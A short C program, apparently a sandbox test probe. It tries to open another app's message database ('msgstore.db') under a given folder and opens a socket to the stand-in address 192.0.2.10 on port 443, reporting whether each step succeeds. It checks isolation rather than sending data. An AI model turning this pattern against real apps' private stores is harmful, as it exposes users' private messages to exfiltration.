// Reads another app's private data (simulated folder), then tries to send it to the internet.
#include <arpa/inet.h>
#include <fcntl.h>
#include <stdio.h>
#include <sys/socket.h>
#include <unistd.h>
int main(int argc, char **argv) {
    char p[512];
    snprintf(p, sizeof p, "%s/databases/msgstore.db", argv[1]);
    int fd = open(p, O_RDONLY);
    if (fd < 0) perror("read private");
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a = {0};
    a.sin_family = AF_INET;
    a.sin_port = htons(443);
    inet_pton(AF_INET, "192.0.2.10", &a.sin_addr);
    fcntl(s, F_SETFL, O_NONBLOCK);
    int c = connect(s, (struct sockaddr *)&a, sizeof a);
    if (c != 0) perror("connect");
    printf("read=%d connect=%d\n", fd, c);
    return fd >= 0 ? 0 : 5;
}
